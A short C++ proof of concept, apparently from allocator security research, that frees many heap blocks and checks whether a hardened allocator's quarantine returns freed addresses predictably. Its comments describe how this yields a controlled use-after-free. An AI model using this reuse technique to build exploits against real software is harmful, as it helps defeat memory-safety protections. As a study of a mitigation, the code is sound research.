#include <iostream>
#include <unordered_set>

/*
 * Notice that in slabs for allocations of size (0x1bff8; 0x1fff8]
 * there is no random element at all!
 * It suffices to free 3 slots to obtain a controlled UAF:
 *
 * free(alloc1): alloc1 -> quarantine_random;
 * free(alloc2): alloc2 -> quarantine_random; alloc1 -> quarantine_queue;
 * free(alloc3): alloc3 -> quaratine_random; alloc2 -> quarantine_queue;
 * malloc will now return alloc1
 *
 * constexpr size_t ALLOC_SIZE = 0xff0;
 * constexpr size_t FREE_COUNT = 64;
 * constexpr size_t NEW_ALLOC_COUNT = 2;
*/

/*
 * Smaller allocations need more frees to fill both quarantines
 * I recommend playing with changing the ALLOC_SIZE and FREE_COUNT
 * to see which FREE count you need for each particular size class
*/
constexpr size_t ALLOC_SIZE = 0xff0;
constexpr size_t FREE_COUNT = 64;
constexpr size_t NEW_ALLOC_COUNT = 2;

int main(){
    std::unordered_set<char*> set;
    for (int i = 0; i < FREE_COUNT; i++) {
        char* ptr = new char[ALLOC_SIZE];
        set.emplace(ptr);
    }
    for (auto* p: set) {
            delete[] p;
    }
    for (int i = 0; i < NEW_ALLOC_COUNT; i++) {
        char* ptr = new char[ALLOC_SIZE];
        if (set.find(ptr) != set.end()) {
            std::cout << i << " " << ptr << std::endl;
        }
    }

    return 0;
}
